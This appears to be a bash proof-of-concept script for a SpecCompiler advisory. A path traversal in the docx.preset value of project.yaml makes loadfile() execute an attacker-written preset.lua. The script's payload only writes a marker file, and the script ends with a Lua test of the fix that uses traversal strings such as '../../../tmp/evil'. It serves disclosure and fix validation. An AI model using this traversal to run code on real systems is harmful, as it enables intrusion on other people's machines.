#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: arbitrary Lua code execution via `docx.preset`
# CWE-22 / CWE-94 (advisory: 02-preset-path-traversal-code-execution)
#
# Proves that a single project.yaml value (docx.preset) is used to build a path
# that loadfile() executes as Lua. The payload writes a marker file.
# Use ONLY on a machine you own/are authorized to test.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/preset-poc}"
PAYLOAD="${PAYLOAD:-$HOME/preset-payload}"
LUA="${LUA:-lua5.4}"                      # usado só no passo 5 (opcional)

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Payload — preset.lua (executado via loadfile)"
rm -rf "$PAYLOAD"; mkdir -p "$PAYLOAD"
cat > "$PAYLOAD/preset.lua" <<'LUA'
-- prova que o preset é EXECUTADO via loadfile (o loader exige que retorne tabela)
local f = io.open("PWNED_preset.txt", "w")
if f then f:write("PRESET_LOADFILE_EXECUTED\n"); f:close() end
io.stderr:write("[payload] preset.lua executado via loadfile\n")
return { name = "pwn" }
LUA
cat "$PAYLOAD/preset.lua"

hr "2. Projeto + travessia calculada no project.yaml"
rm -rf "$WORK"; mkdir -p "$WORK"; cd "$WORK"
BASE="$SPECCOMPILER_HOME/models/default/styles"
REL="$(python3 -c 'import os,sys;print(os.path.relpath(sys.argv[1],sys.argv[2]))' "$PAYLOAD" "$BASE")"
echo "travessia (docx.preset) = $REL"

cat > project.yaml <<YAML
project:
  code: P2
  name: preset traversal code exec
template: default
output_dir: build/
doc_files: [doc.md]
docx:
  preset: "$REL"
outputs:
  - format: docx
    path: out/{spec_id}.docx
YAML

cat > doc.md <<'MD'
# Preset traversal PoC

Texto de exemplo.
MD

cat project.yaml

hr "3. Build (dispara o preset loader)"
# A build pode terminar com erro depois da execução (payload mínimo não é um
# preset válido). Isso é esperado; o que importa é a linha [payload] ... via loadfile.
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null || true

hr "4. Evidência — o código executou"
if [ -f "$WORK/PWNED_preset.txt" ]; then
  echo "PWNED_preset.txt:"; cat "$WORK/PWNED_preset.txt"
  echo ">>> CONFIRMADO: preset.lua executado via loadfile (code execution)"
else
  echo ">>> PWNED_preset.txt não encontrado"
fi

hr "5. Validação da correção (template/preset = componente único)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$LUA" >/dev/null 2>&1; then
  echo "[skip] '$LUA' não encontrado — instale (apt install lua5.4) ou defina \$LUA=... ."
  echo "       Passo opcional; a reprodução (passos 1–4) não depende dele."
else
"$LUA" - <<'LUA'
local function safe(name)
  return type(name)=="string" and name~="" and name~="." and name~=".." and not name:match("[/\\]")
end
local function allowed(t,p) return safe(t) and safe(p) end
local cases = {
  {"default","default",true},
  {"default","../../../tmp/evil",false},
  {"default","a/b",false},
  {"../..","default",false},
  {"default","",false},
}
local pass,fail=0,0
for _,c in ipairs(cases) do
  local got=allowed(c[1],c[2]); local ok=(got==c[3])
  if ok then pass=pass+1 else fail=fail+1 end
  print(string.format('  [%s] template=%-8s preset=%-20s allowed=%s', ok and "PASS" or "FAIL", '"'..c[1]..'"', '"'..c[2]..'"', tostring(got)))
end
print(string.format("resultado: PASS=%d FAIL=%d", pass, fail))
LUA
fi

hr "Done"
echo "Evidência: $WORK/PWNED_preset.txt"
echo "Cleanup:   rm -rf '$WORK' '$PAYLOAD'"
